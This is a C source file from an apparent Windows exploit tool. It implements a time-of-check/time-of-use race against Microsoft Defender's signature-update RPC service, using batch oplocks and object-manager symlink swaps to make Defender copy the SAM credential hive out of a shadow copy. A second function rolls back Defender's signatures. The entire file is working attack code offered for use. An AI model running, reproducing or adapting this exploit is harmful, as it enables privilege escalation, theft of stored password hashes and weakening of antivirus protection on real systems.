#include "race.h"
#include "../rpc/windefend_h.h"
#include <objbase.h>

#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "ole32.lib")

// ---------------------------------------------------------------------------
// Create an NTFS junction (mount point reparse) from a directory to an NT path
// ---------------------------------------------------------------------------

BOOL CreateJunctionPoint(const WCHAR* wszJunction, const WCHAR* wszTargetNT)
{
    // The junction directory must exist and be empty
    CreateDirectoryW(wszJunction, NULL);

    HANDLE hDir = CreateFileW(
        wszJunction,
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_BACKUP_SEMANTICS | FILE_FLAG_OPEN_REPARSE_POINT,
        NULL
    );

    if (hDir == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to open junction dir: %u", GetLastError());
        return FALSE;
    }

    // Build the reparse data buffer.
    // For filesystem targets the caller passes "C:\foo" and we prefix \??\.
    // For object-manager targets (e.g. \BaseNamedObjects\Restricted) the
    // caller passes the path already starting with '\' and we use it as-is.
    WCHAR wszNtTarget[MAX_PATH];
    if (wszTargetNT[0] == L'\\') {
        wcscpy_s(wszNtTarget, MAX_PATH, wszTargetNT);
    } else {
        wsprintfW(wszNtTarget, L"\\??\\%s", wszTargetNT);
    }
    // Buffer construction ported byte-for-byte from upstream
    // (FunnyApp.cpp:3229-3243). Mount-point junctions use:
    //   substitute name (no null), 1 null wchar, print name = 1 null wchar
    // ReparseDataLength = pathbuffersz which is:
    //   targetsz + printnamesz + 12  (12 = 4 USHORTs metadata + extra slack)
    DWORD targetsz    = (DWORD)(wcslen(wszNtTarget) * sizeof(WCHAR));
    DWORD printnamesz = 1 * sizeof(WCHAR);
    DWORD pathbuffersz = targetsz + printnamesz + 12;
    DWORD totalsz = pathbuffersz + 8;  // 8 = REPARSE_DATA_BUFFER header

    PREPARSE_MOUNT_POINT_BUFFER pBuf = (PREPARSE_MOUNT_POINT_BUFFER)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, totalsz
    );
    if (!pBuf) {
        CloseHandle(hDir);
        return FALSE;
    }

    pBuf->ReparseTag           = IO_REPARSE_TAG_MOUNT_POINT;
    pBuf->ReparseDataLength    = (WORD)pathbuffersz;
    pBuf->Reserved             = 0;
    pBuf->SubstituteNameOffset = 0;
    pBuf->SubstituteNameLength = (WORD)targetsz;
    // copy substitute name + its null terminator
    memcpy(pBuf->PathBuffer, wszNtTarget, targetsz + sizeof(WCHAR));
    pBuf->PrintNameOffset = (WORD)(targetsz + sizeof(WCHAR));
    pBuf->PrintNameLength = (WORD)printnamesz;
    // print name = single null wchar (already zero from HEAP_ZERO_MEMORY)

    DWORD cbReturned;
    BOOL bResult = DeviceIoControl(
        hDir,
        FSCTL_SET_REPARSE_POINT,
        pBuf,
        totalsz,
        NULL, 0,
        &cbReturned,
        NULL
    );

    HeapFree(GetProcessHeap(), 0, pBuf);
    CloseHandle(hDir);

    if (!bResult) {
        LOG_ERR("FSCTL_SET_REPARSE_POINT failed: %u", GetLastError());
        return FALSE;
    }

    LOG_OK("Junction created: %S -> %S", wszJunction, wszTargetNT);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Create an object manager symbolic link
// ---------------------------------------------------------------------------

BOOL CreateObjMgrSymlink(const WCHAR* wszLinkPath, const WCHAR* wszTarget)
{
    UNICODE_STRING usLink, usTarget;
    OBJECT_ATTRIBUTES oa;
    HANDLE hLink = NULL;
    NTSTATUS status;

    g_Nt.RtlInitUnicodeString(&usLink, wszLinkPath);
    g_Nt.RtlInitUnicodeString(&usTarget, wszTarget);

    memset(&oa, 0, sizeof(oa));
    oa.Length = sizeof(OBJECT_ATTRIBUTES);
    oa.ObjectName = &usLink;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    status = g_Nt.NtCreateSymbolicLinkObject(
        &hLink,
        SYMBOLIC_LINK_ALL_ACCESS,
        &oa,
        &usTarget
    );

    if (!NT_SUCCESS(status)) {
        LOG_ERR("NtCreateSymbolicLinkObject failed: 0x%08X", status);
        return FALSE;
    }

    // Keep handle open — link disappears when handle is closed
    LOG_OK("ObjMgr symlink: %S -> %S", wszLinkPath, wszTarget);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Trigger Defender signature update via RPC
// ---------------------------------------------------------------------------

// Thread-friendly RPC wrapper used by ExecuteRace
typedef struct _RPC_WORKER_CTX {
    const WCHAR* wszUpdateDir;
    long         lResult;
    long         lOutStatus;
    HANDLE       hDoneEvent;
} RPC_WORKER_CTX;

static DWORD WINAPI RpcWorkerThread(LPVOID lpParam)
{
    RPC_WORKER_CTX* p = (RPC_WORKER_CTX*)lpParam;
    TriggerDefenderUpdate(p->wszUpdateDir);
    if (p->hDoneEvent) SetEvent(p->hDoneEvent);
    return 0;
}

BOOL RollbackDefenderEngine(void)
{
    RPC_STATUS rpcStatus;
    RPC_WSTR pszBinding = NULL;

    rpcStatus = RpcStringBindingComposeW(
        NULL,
        (RPC_WSTR)L"ncalrpc",
        NULL,
        (RPC_WSTR)L"IMpService77BDAF73-B396-481F-9042-AD358843EC24",
        NULL,
        &pszBinding);
    if (rpcStatus != RPC_S_OK) {
        LOG_ERR("Rollback: RpcStringBindingComposeW failed: %u", rpcStatus);
        return FALSE;
    }

    rpcStatus = RpcBindingFromStringBindingW(pszBinding, &windefend_IfHandle);
    RpcStringFreeW(&pszBinding);
    if (rpcStatus != RPC_S_OK) {
        LOG_ERR("Rollback: RpcBindingFromStringBindingW failed: %u", rpcStatus);
        return FALSE;
    }

    long lOutStatus = 0;
    long lResult = Proc43_ServerMpRollbackEngineSignature(
        windefend_IfHandle,
        0,    // arg_1: signature type AntiVirus
        0,    // arg_2: rollback target 0 (nearest valid prior)
        &lOutStatus);
    LOG_OK("Proc43 (rollback) returned: 0x%08lX (out_status: 0x%08lX)", lResult, lOutStatus);

    RpcBindingFree(&windefend_IfHandle);
    return (lResult == 0);
}

BOOL TriggerDefenderUpdate(const WCHAR* wszUpdateDir)
{
    RPC_STATUS rpcStatus;
    RPC_WSTR pszBinding = NULL;

    // Create binding from string
    rpcStatus = RpcStringBindingComposeW(
        NULL,                                       // UUID (not needed for implicit)
        (RPC_WSTR)L"ncalrpc",                      // Protocol sequence
        NULL,                                       // Network address (local)
        (RPC_WSTR)L"IMpService77BDAF73-B396-481F-9042-AD358843EC24",  // Endpoint
        NULL,                                       // Options
        &pszBinding
    );

    if (rpcStatus != RPC_S_OK) {
        LOG_ERR("RpcStringBindingComposeW failed: %u", rpcStatus);
        return FALSE;
    }

    rpcStatus = RpcBindingFromStringBindingW(pszBinding, &windefend_IfHandle);
    RpcStringFreeW(&pszBinding);

    if (rpcStatus != RPC_S_OK) {
        LOG_ERR("RpcBindingFromStringBindingW failed: %u", rpcStatus);
        return FALSE;
    }

    LOG_INFO("RPC binding established to Defender service");

    // Call Proc42 — ServerMpUpdateEngineSignature
    // Real signature: (handle_t, long arg_1, wchar_t* path, long* out_status)
    long lResult = 0;
    long lOutStatus = 0;

    lResult = Proc42_ServerMpUpdateEngineSignature(
        windefend_IfHandle,
        0,
        (wchar_t*)wszUpdateDir,
        &lOutStatus);
    LOG_OK("Proc42 returned: 0x%08lX (out_status: 0x%08lX)", lResult, lOutStatus);

    RpcBindingFree(&windefend_IfHandle);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Oplock context for the race
// ---------------------------------------------------------------------------

typedef struct _OPLOCK_RACE_CTX {
    HANDLE              hOplockFile;
    OVERLAPPED          Ovl;
    const WCHAR*        wszUpdateDir;     // filesystem dir (still used for cleanup)
    const WCHAR*        wszVSSDevice;
    const WCHAR*        wszTargetFile;
    WCHAR*              wszOutFile;
    BOOL                bSuccess;
    HANDLE              hOplockBroken;

    // Obj-mgr indirection (upstream BlueHammer commit bed154d technique)
    HANDLE              hObjWorkDir;      // \Sessions\<sid>\BaseNamedObjects\<UUID>
    HANDLE              hWdSymlink;       // <objworkdir>\WDUpdateDirectory
    HANDLE              hLeakSymlink;     // <objworkdir>\mpengine.dll  (created on break)
    WCHAR               wszObjDirPath[MAX_PATH];   // \Sessions\<sid>\BaseNamedObjects\<UUID>
} OPLOCK_RACE_CTX;

// Thread that waits for oplock break and does the obj-mgr swap.
//
// Pre-state (set up in ExecuteRace before dispatching Proc42):
//   hObjWorkDir = \Sessions\<sid>\BaseNamedObjects\<UUID>      (obj-mgr dir)
//   hWdSymlink  = <objworkdir>\WDUpdateDirectory               (obj-mgr link)
//                 → \??\<filesystem update dir>
//   Defender called via path:
//     \\?\GLOBALROOT\Sessions\<sid>\BaseNamedObjects\<UUID>\WDUpdateDirectory\mpengine.dll
//
// Post-swap state (after this thread runs):
//   WDUpdateDirectory  → <objworkdir>           (self-loop)
//   <objworkdir>\mpengine.dll  → \??\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\Windows\System32\config\SAM
// So Defender's resumed open walks pure obj-mgr → device → SAM.
static DWORD WINAPI OplockBreakThread(LPVOID lpParam)
{
    OPLOCK_RACE_CTX* pCtx = (OPLOCK_RACE_CTX*)lpParam;

    LOG_INFO("Waiting for oplock break on mpengine.dll...");

    DWORD cbReturned;
    GetOverlappedResult(pCtx->hOplockFile, &pCtx->Ovl, &cbReturned, TRUE);

    LOG_OK("Oplock broken — Defender opened mpengine.dll");
    SetEvent(pCtx->hOplockBroken);

    // Step 1: Drop the original WDUpdateDirectory symlink (which points to
    //         the filesystem update dir). Object-manager symlink names are
    //         removed when the handle is closed.
    if (pCtx->hWdSymlink) {
        g_Nt.NtClose(pCtx->hWdSymlink);
        pCtx->hWdSymlink = NULL;
    }

    // Step 2: Re-create WDUpdateDirectory as a SELF-LOOP pointing at
    //         hObjWorkDir. After resolution, Defender's path becomes
    //         \Sessions\<sid>\BaseNamedObjects\<UUID>\mpengine.dll
    //         which lives entirely in obj-mgr namespace.
    {
        UNICODE_STRING usName;
        OBJECT_ATTRIBUTES oa;
        g_Nt.RtlInitUnicodeString(&usName, L"WDUpdateDirectory");
        memset(&oa, 0, sizeof(oa));
        oa.Length     = sizeof(oa);
        oa.ObjectName = &usName;
        oa.RootDirectory = pCtx->hObjWorkDir;
        oa.Attributes = OBJ_CASE_INSENSITIVE;

        UNICODE_STRING usTarget;
        g_Nt.RtlInitUnicodeString(&usTarget, pCtx->wszObjDirPath);

        NTSTATUS st = g_Nt.NtCreateSymbolicLinkObject(
            &pCtx->hWdSymlink, SYMBOLIC_LINK_ALL_ACCESS, &oa, &usTarget);
        if (!NT_SUCCESS(st)) {
            LOG_ERR("Recreate WDUpdateDirectory self-loop failed: 0x%08X", st);
            CloseHandle(pCtx->hOplockFile);
            pCtx->hOplockFile = NULL;
            pCtx->bSuccess = FALSE;
            return 1;
        }
    }
    LOG_OK("Re-pointed WDUpdateDirectory -> %S (self-loop)", pCtx->wszObjDirPath);

    // Step 3: Create mpengine.dll symlink in <objworkdir> targeting
    //         \??\GLOBALROOT\Device\HarddiskVolumeShadowCopy<N>\<targetfile>
    {
        UNICODE_STRING usName;
        OBJECT_ATTRIBUTES oa;
        g_Nt.RtlInitUnicodeString(&usName, L"mpengine.dll");
        memset(&oa, 0, sizeof(oa));
        oa.Length     = sizeof(oa);
        oa.ObjectName = &usName;
        oa.RootDirectory = pCtx->hObjWorkDir;
        oa.Attributes = OBJ_CASE_INSENSITIVE;

        WCHAR wszTarget[MAX_PATH];
        wsprintfW(wszTarget, L"\\??\\GLOBALROOT%s%s",
                  pCtx->wszVSSDevice, pCtx->wszTargetFile);

        UNICODE_STRING usTarget;
        g_Nt.RtlInitUnicodeString(&usTarget, wszTarget);

        NTSTATUS st = g_Nt.NtCreateSymbolicLinkObject(
            &pCtx->hLeakSymlink, SYMBOLIC_LINK_ALL_ACCESS, &oa, &usTarget);
        if (!NT_SUCCESS(st)) {
            LOG_ERR("Create mpengine.dll leak symlink failed: 0x%08X", st);
            CloseHandle(pCtx->hOplockFile);
            pCtx->hOplockFile = NULL;
            pCtx->bSuccess = FALSE;
            return 1;
        }
        LOG_OK("Leak symlink: <objworkdir>\\mpengine.dll -> %S", wszTarget);
    }

    // Step 4: Release the oplock — Defender's open resumes and walks the
    //         pure obj-mgr chain to the snapshot SAM.
    CloseHandle(pCtx->hOplockFile);
    pCtx->hOplockFile = NULL;

    pCtx->bSuccess = TRUE;
    LOG_OK("Race primitives in place — Defender will follow obj-mgr chain");
    return 0;
}

// ---------------------------------------------------------------------------
// Main race execution
// ---------------------------------------------------------------------------

BOOL ExecuteRace(
    const WCHAR* wszUpdateDir,
    const WCHAR* wszVSSDevice,
    const WCHAR* wszTargetFile,
    WCHAR* wszOutFile
)
{
    LOG_INFO("=== TOCTOU Race: Stage Begin ===");

    // ---- Step 1: Snapshot existing Definition Updates subdirs ----
    // After the race we'll diff against this set to find the new dir
    // Defender created for OUR run.
    WCHAR wszExistingDirs[64][MAX_PATH];
    DWORD nExistingDirs = 0;
    {
        WCHAR wszSearch[MAX_PATH];
        wsprintfW(wszSearch, L"%s\\*", WD_UPDATE_BASE);
        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW(wszSearch, &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if ((fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) &&
                    fd.cFileName[0] != L'.' && nExistingDirs < 64) {
                    wcscpy_s(wszExistingDirs[nExistingDirs++], MAX_PATH, fd.cFileName);
                }
            } while (FindNextFileW(hFind, &fd));
            FindClose(hFind);
        }
    }
    LOG_INFO("Snapshot of existing Definition Updates subdirs: %u", nExistingDirs);

    // ---- Step 2: Build the obj-mgr indirection ----
    // (a) Create \Sessions\<sid>\BaseNamedObjects\<UUID> obj-mgr dir
    // (b) Create <objworkdir>\WDUpdateDirectory symlink → \??\<filesystem dir>
    // (c) Hand Proc42 the GLOBALROOT path through that symlink
    OPLOCK_RACE_CTX raceCtx = { 0 };
    raceCtx.wszUpdateDir  = wszUpdateDir;
    raceCtx.wszVSSDevice  = wszVSSDevice;
    raceCtx.wszTargetFile = wszTargetFile;
    raceCtx.wszOutFile    = wszOutFile;

    DWORD dwSessionId = 0;
    ProcessIdToSessionId(GetCurrentProcessId(), &dwSessionId);

    // Generate per-run UUID for the obj-mgr dir name
    GUID guid;
    if (CoCreateGuid(&guid) != S_OK) {
        LOG_ERR("CoCreateGuid failed");
        return FALSE;
    }
    WCHAR wszGuid[64];
    StringFromGUID2(guid, wszGuid, 64);

    wsprintfW(raceCtx.wszObjDirPath, L"\\Sessions\\%u\\BaseNamedObjects\\%s",
              dwSessionId, wszGuid);

    // Create the obj-mgr directory
    {
        UNICODE_STRING usName;
        OBJECT_ATTRIBUTES oa;
        g_Nt.RtlInitUnicodeString(&usName, raceCtx.wszObjDirPath);
        memset(&oa, 0, sizeof(oa));
        oa.Length = sizeof(oa);
        oa.ObjectName = &usName;
        oa.Attributes = OBJ_CASE_INSENSITIVE;

        NTSTATUS st = g_Nt.NtCreateDirectoryObjectEx(
            &raceCtx.hObjWorkDir, GENERIC_ALL, &oa, NULL, 0);
        if (!NT_SUCCESS(st)) {
            LOG_ERR("NtCreateDirectoryObjectEx(%S) failed: 0x%08X",
                    raceCtx.wszObjDirPath, st);
            return FALSE;
        }
    }
    LOG_OK("Created obj-mgr dir: %S", raceCtx.wszObjDirPath);

    // Create WDUpdateDirectory symlink → \??\<filesystem update dir>
    {
        UNICODE_STRING usName;
        OBJECT_ATTRIBUTES oa;
        g_Nt.RtlInitUnicodeString(&usName, L"WDUpdateDirectory");
        memset(&oa, 0, sizeof(oa));
        oa.Length = sizeof(oa);
        oa.ObjectName = &usName;
        oa.RootDirectory = raceCtx.hObjWorkDir;
        oa.Attributes = OBJ_CASE_INSENSITIVE;

        WCHAR wszFsTarget[MAX_PATH];
        wsprintfW(wszFsTarget, L"\\??\\%s", wszUpdateDir);

        UNICODE_STRING usTarget;
        g_Nt.RtlInitUnicodeString(&usTarget, wszFsTarget);

        NTSTATUS st = g_Nt.NtCreateSymbolicLinkObject(
            &raceCtx.hWdSymlink, SYMBOLIC_LINK_ALL_ACCESS, &oa, &usTarget);
        if (!NT_SUCCESS(st)) {
            LOG_ERR("Create WDUpdateDirectory symlink failed: 0x%08X", st);
            g_Nt.NtClose(raceCtx.hObjWorkDir); raceCtx.hObjWorkDir = NULL;
            return FALSE;
        }
        LOG_OK("Created WDUpdateDirectory symlink -> %S", wszFsTarget);
    }

    // The path Defender will receive
    WCHAR wszGlobalRootDir[MAX_PATH];
    wsprintfW(wszGlobalRootDir, L"\\\\?\\GLOBALROOT\\Sessions\\%u\\BaseNamedObjects\\%s\\WDUpdateDirectory",
              dwSessionId, wszGuid);
    LOG_INFO("Defender will see: %S", wszGlobalRootDir);

    // ---- Step 3: Open mpengine.dll via the GLOBALROOT path, set batch oplock ----
    WCHAR wszVdmPath[MAX_PATH];
    wsprintfW(wszVdmPath, L"%s\\mpengine.dll", wszGlobalRootDir);

    HANDLE hVdm = CreateFileW(
        wszVdmPath,
        GENERIC_READ | DELETE | SYNCHRONIZE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_FLAG_OVERLAPPED,
        NULL
    );
    if (hVdm == INVALID_HANDLE_VALUE) {
        LOG_ERR("Failed to open mpengine.dll via GLOBALROOT for oplock: %u", GetLastError());
        if (raceCtx.hWdSymlink)  { g_Nt.NtClose(raceCtx.hWdSymlink);  raceCtx.hWdSymlink  = NULL; }
        if (raceCtx.hObjWorkDir) { g_Nt.NtClose(raceCtx.hObjWorkDir); raceCtx.hObjWorkDir = NULL; }
        return FALSE;
    }

    raceCtx.hOplockFile   = hVdm;
    raceCtx.hOplockBroken = CreateEventW(NULL, TRUE, FALSE, NULL);
    raceCtx.Ovl.hEvent    = CreateEventW(NULL, TRUE, FALSE, NULL);

    DWORD cbReturned;
    DeviceIoControl(hVdm, FSCTL_REQUEST_BATCH_OPLOCK, NULL, 0, NULL, 0, &cbReturned, &raceCtx.Ovl);
    if (GetLastError() != ERROR_IO_PENDING) {
        LOG_ERR("Failed to request batch oplock: %u", GetLastError());
        CloseHandle(hVdm); CloseHandle(raceCtx.hOplockBroken); CloseHandle(raceCtx.Ovl.hEvent);
        if (raceCtx.hWdSymlink)  { g_Nt.NtClose(raceCtx.hWdSymlink);  raceCtx.hWdSymlink  = NULL; }
        if (raceCtx.hObjWorkDir) { g_Nt.NtClose(raceCtx.hObjWorkDir); raceCtx.hObjWorkDir = NULL; }
        return FALSE;
    }
    LOG_OK("Batch oplock set on mpengine.dll (via GLOBALROOT)");

    // ---- Step 4: Start oplock break handler thread ----
    HANDLE hOplockThread = CreateThread(NULL, 0, OplockBreakThread, &raceCtx, 0, NULL);
    if (!hOplockThread) {
        LOG_ERR("CreateThread(OplockBreak) failed");
        CloseHandle(hVdm); CloseHandle(raceCtx.hOplockBroken); CloseHandle(raceCtx.Ovl.hEvent);
        if (raceCtx.hWdSymlink)  { g_Nt.NtClose(raceCtx.hWdSymlink);  raceCtx.hWdSymlink  = NULL; }
        if (raceCtx.hObjWorkDir) { g_Nt.NtClose(raceCtx.hObjWorkDir); raceCtx.hObjWorkDir = NULL; }
        return FALSE;
    }

    // ---- Step 5: Dispatch RPC worker — Proc42 receives the GLOBALROOT path ----
    RPC_WORKER_CTX rpcCtx = { 0 };
    rpcCtx.wszUpdateDir = wszGlobalRootDir;   // <-- the obj-mgr indirected path
    rpcCtx.hDoneEvent   = CreateEventW(NULL, TRUE, FALSE, NULL);
    HANDLE hRpcThread = CreateThread(NULL, 0, RpcWorkerThread, &rpcCtx, 0, NULL);
    if (!hRpcThread) {
        LOG_ERR("CreateThread(RpcWorker) failed: %u", GetLastError());
        TerminateThread(hOplockThread, 1);
        CloseHandle(hOplockThread); CloseHandle(hVdm);
        CloseHandle(raceCtx.hOplockBroken); CloseHandle(raceCtx.Ovl.hEvent);
        CloseHandle(rpcCtx.hDoneEvent);
        return FALSE;
    }
    LOG_INFO("Proc42 dispatched in worker thread");

    // ---- Step 5: Wait for both threads to settle ----
    HANDLE both[2] = { hOplockThread, hRpcThread };
    WaitForMultipleObjects(2, both, TRUE, 60000);

    CloseHandle(hOplockThread);
    CloseHandle(hRpcThread);
    CloseHandle(raceCtx.hOplockBroken);
    if (raceCtx.Ovl.hEvent) CloseHandle(raceCtx.Ovl.hEvent);
    CloseHandle(rpcCtx.hDoneEvent);

    // Tear down obj-mgr indirection (handles unname themselves on close)
    if (raceCtx.hLeakSymlink) { g_Nt.NtClose(raceCtx.hLeakSymlink); raceCtx.hLeakSymlink = NULL; }
    if (raceCtx.hWdSymlink)   { g_Nt.NtClose(raceCtx.hWdSymlink);   raceCtx.hWdSymlink   = NULL; }
    if (raceCtx.hObjWorkDir)  { g_Nt.NtClose(raceCtx.hObjWorkDir);  raceCtx.hObjWorkDir  = NULL; }

    if (!raceCtx.bSuccess) {
        LOG_ERR("Race failed");
        return FALSE;
    }

    // ---- Step 6: Diff Definition Updates dirs to find the new one ----
    WCHAR wszNewDef[MAX_PATH] = { 0 };
    {
        WCHAR wszSearch[MAX_PATH];
        wsprintfW(wszSearch, L"%s\\*", WD_UPDATE_BASE);
        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW(wszSearch, &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if ((fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) &&
                    fd.cFileName[0] != L'.') {
                    BOOL bWasExisting = FALSE;
                    for (DWORD i = 0; i < nExistingDirs; i++) {
                        if (_wcsicmp(wszExistingDirs[i], fd.cFileName) == 0) {
                            bWasExisting = TRUE; break;
                        }
                    }
                    if (!bWasExisting) {
                        wsprintfW(wszNewDef, L"%s\\%s", WD_UPDATE_BASE, fd.cFileName);
                        break;
                    }
                }
            } while (FindNextFileW(hFind, &fd));
            FindClose(hFind);
        }
    }

    if (!wszNewDef[0]) {
        LOG_ERR("No new Definition Updates subdir found after race");
        return FALSE;
    }
    LOG_OK("Defender's new subdir: %S", wszNewDef);

    wsprintfW(wszOutFile, L"%s\\mpengine.dll", wszNewDef);
    if (GetFileAttributesW(wszOutFile) == INVALID_FILE_ATTRIBUTES) {
        LOG_ERR("New subdir has no mpengine.dll: %S", wszOutFile);
        return FALSE;
    }
    LOG_OK("Leaked file: %S", wszOutFile);
    return TRUE;
}
